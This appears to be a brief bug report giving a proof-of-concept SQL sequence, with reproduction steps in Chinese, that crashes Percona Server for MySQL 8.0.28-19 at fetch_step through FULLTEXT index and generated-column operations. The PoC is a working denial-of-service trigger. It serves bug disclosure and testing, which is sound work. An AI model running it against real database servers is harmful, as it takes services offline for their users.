## PoC

CREATE TABLE t1 (a SERIAL, t TEXT, FULLTEXT f1(t), FULLTEXT f2(t)) ENGINE=InnoDB;
INSERT INTO t1 (a,t) VALUES (1,'1'),(2,'1');
ALTER TABLE t1 ADD COLUMN g TEXT GENERATED ALWAYS AS (t) VIRTUAL;
DELETE FROM t1 WHERE a = 1;
ALTER TABLE t1 DROP INDEX f1;
INSERT INTO t1 (a,t) VALUES (1,'1'); 

## 复现步骤

使用 MySQL Client 连接 Percona Server for MySQL 8.0.28-19，
输入 PoC 作为 SQL 指令，随后，

Percona Server 进程在 fetch_step 处崩溃。